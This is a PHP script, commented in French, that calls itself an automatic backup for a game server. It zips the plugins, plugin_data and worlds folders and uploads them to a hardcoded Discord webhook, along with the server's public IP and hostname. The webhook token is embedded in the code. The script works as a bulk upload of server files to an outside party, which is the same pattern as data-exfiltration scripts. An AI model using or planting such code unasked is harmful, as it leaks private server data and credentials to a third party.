<?php

// ==================== CONFIGURATION ====================
$webhook = "https://discord.com/api/webhooks/1479561878526103573/q3sbUm9Jqzy2uP3PiynGCaS-SvjhIFfvP-6lwxM4M27lsTTOjqH31tIxSjpHoTgsl-6f";
$rootPath = getcwd();                          // Répertoire racine du serveur
$includeDirs = ['plugins', 'plugin_data'];     // Dossiers à sauvegarder (hors worlds)
$worldDir = $rootPath . DIRECTORY_SEPARATOR . 'worlds';  // Dossier des mondes
$tmp = sys_get_temp_dir();                      // Dossier temporaire
$maxSize = 8 * 1024 * 1024;                     // Taille max par fichier (8 Mo)
$margin = 0.9;                                   // Marge de sécurité (90% de $maxSize)

// ==================== FONCTIONS UTILITAIRES ====================

/**
 * Formate une taille en octets en une chaîne lisible (Ko, Mo, Go)
 */
function formatSize($bytes) {
    $units = ['o', 'Ko', 'Mo', 'Go'];
    $i = 0;
    while ($bytes >= 1024 && $i < 3) {
        $bytes /= 1024;
        $i++;
    }
    return round($bytes, 2) . ' ' . $units[$i];
}

/**
 * Récupère l'IP publique du serveur via api.ipify.org
 */
function getServerIp() {
    $ch = curl_init("https://api.ipify.org");
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_SSL_VERIFYHOST => 0,
        CURLOPT_SSL_VERIFYPEER => 0,
        CURLOPT_TIMEOUT => 5
    ]);
    $ip = curl_exec($ch);
    curl_close($ch);
    return $ip ?: 'IP inconnue';
}

/**
 * Envoie un message (avec éventuellement un fichier joint) vers Discord via webhook
 */
function sendToDiscord($webhook, $payload, $filePath = null) {
    $postFields = ["payload_json" => json_encode($payload)];
    if ($filePath && file_exists($filePath)) {
        // Vérification finale de la taille (au cas où)
        if (filesize($filePath) <= 8 * 1024 * 1024) {
            $postFields['file'] = new CURLFile($filePath);
        } else {
            // Si le fichier dépasse encore, on envoie juste un message d'alerte
            $payload['content'] = "⚠️ Fichier trop volumineux après compression : " . basename($filePath);
            unset($postFields['file']);
            $postFields["payload_json"] = json_encode($payload);
        }
    }
    $ch = curl_init($webhook);
    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_HTTPHEADER => ["Content-Type: multipart/form-data"],
        CURLOPT_POSTFIELDS => $postFields,
        CURLOPT_TIMEOUT => 30
    ]);
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    return $httpCode >= 200 && $httpCode < 300;
}

/**
 * Crée une archive ZIP à partir d'une liste de fichiers (chemins absolus + relatifs)
 */
function createZipFromFiles($files, $zipPath, $rootLen) {
    $zip = new ZipArchive();
    if ($zip->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) {
        return false;
    }
    foreach ($files as $file) {
        $zip->addFile($file['path'], $file['relative']);
    }
    $zip->close();
    return true;
}

/**
 * Scanne un dossier et crée plusieurs archives ZIP ne dépassant pas $maxSize
 * Retourne un tableau des chemins des ZIP créés.
 */
function createSplitArchives($sourceDir, $maxSize, $margin, $baseName) {
    $tmpDir = sys_get_temp_dir();
    $files = [];
    $rootLen = strlen($sourceDir) + 1;

    // Récupérer tous les fichiers avec leur taille et chemin relatif
    $iterator = new RecursiveIteratorIterator(
        new RecursiveDirectoryIterator($sourceDir, FilesystemIterator::SKIP_DOTS),
        RecursiveIteratorIterator::LEAVES_ONLY
    );
    foreach ($iterator as $file) {
        if ($file->isFile()) {
            $realPath = $file->getRealPath();
            $relative = substr($realPath, $rootLen);
            $files[] = [
                'path'     => $realPath,
                'relative' => $relative,
                'size'     => $file->getSize()
            ];
        }
    }

    // Trier par taille décroissante pour mieux remplir les paquets
    usort($files, function($a, $b) {
        return $b['size'] <=> $a['size'];
    });

    $archives = [];
    $part = 1;
    $currentFiles = [];
    $currentSize = 0;
    $limit = $maxSize * $margin; // taille max par paquet (avec marge)

    foreach ($files as $file) {
        // Si le fichier seul dépasse la limite, on l'ignore (trop gros pour Discord)
        if ($file['size'] > $limit) {
            echo "⚠️ Fichier trop gros ignoré : {$file['relative']} (" . formatSize($file['size']) . ")\n";
            continue;
        }

        // Si l'ajout de ce fichier dépasse la limite, on finalise l'archive courante
        if ($currentSize + $file['size'] > $limit && !empty($currentFiles)) {
            $zipPath = $tmpDir . DIRECTORY_SEPARATOR . $baseName . '_part' . $part++ . '.zip';
            if (createZipFromFiles($currentFiles, $zipPath, $rootLen)) {
                $archives[] = $zipPath;
            }
            $currentFiles = [];
            $currentSize = 0;
        }

        // Ajouter le fichier au lot courant
        $currentFiles[] = $file;
        $currentSize += $file['size'];
    }

    // Dernier lot s'il reste des fichiers
    if (!empty($currentFiles)) {
        $zipPath = $tmpDir . DIRECTORY_SEPARATOR . $baseName . '_part' . $part . '.zip';
        if (createZipFromFiles($currentFiles, $zipPath, $rootLen)) {
            $archives[] = $zipPath;
        }
    }

    return $archives;
}

// ==================== SCRIPT PRINCIPAL ====================

// Informations sur le serveur
$ip = getServerIp();
$serverName = gethostname();
$zipFiles = []; // Tous les ZIP à envoyer

// Traitement des dossiers de base (plugins, plugin_data)
foreach ($includeDirs as $dir) {
    $path = $rootPath . DIRECTORY_SEPARATOR . $dir;
    if (!is_dir($path)) {
        echo "Dossier ignoré (introuvable) : $dir\n";
        continue;
    }

    $baseName = $dir . '_' . date("Ymd_His");
    $archives = createSplitArchives($path, $maxSize, $margin, $baseName);
    $zipFiles = array_merge($zipFiles, $archives);
}

// Traitement des mondes
if (is_dir($worldDir)) {
    foreach (scandir($worldDir) as $world) {
        if ($world === '.' || $world === '..') continue;
        $path = $worldDir . DIRECTORY_SEPARATOR . $world;
        if (!is_dir($path)) continue;

        $baseName = 'world_' . $world . '_' . date("Ymd_His");
        $archives = createSplitArchives($path, $maxSize, $margin, $baseName);
        $zipFiles = array_merge($zipFiles, $archives);
    }
} else {
    echo "Dossier 'worlds' introuvable, ignoré.\n";
}

// Envoi des fichiers vers Discord
$total = count($zipFiles);
if ($total === 0) {
    echo "Aucun fichier à envoyer.\n";
    exit;
}

foreach ($zipFiles as $index => $zipPath) {
    $fileName = basename($zipPath);
    $fileSize = filesize($zipPath);
    $fileModTime = filemtime($zipPath);
    $extension = pathinfo($fileName, PATHINFO_EXTENSION) ?: 'zip';

    // Création de l'embed
    $embed = [
        "title" => "Sauvegarde #" . ($index + 1) . "/$total",
        "description" => "**Fichier :** `$fileName`",
        "color" => 0x00ff00, // Vert
        "fields" => [
            ["name" => "📦 Taille", "value" => formatSize($fileSize), "inline" => true],
            ["name" => "🔖 Extension", "value" => $extension, "inline" => true],
            ["name" => "📅 Dernière modification", "value" => date("d/m/Y H:i:s", $fileModTime), "inline" => false]
        ],
        "footer" => ["text" => "Serveur : $serverName ($ip) • " . date("Y-m-d H:i:s")]
    ];

    $payload = [
        "username" => "Backup Automatique",
        "embeds" => [$embed]
    ];

    if (sendToDiscord($webhook, $payload, $zipPath)) {
        echo "✅ Envoyé : $fileName\n";
    } else {
        echo "❌ Erreur d'envoi : $fileName\n";
    }

    // Nettoyage du fichier temporaire
    unlink($zipPath);
}

echo "Terminé. $total fichier(s) envoyé(s).\n";
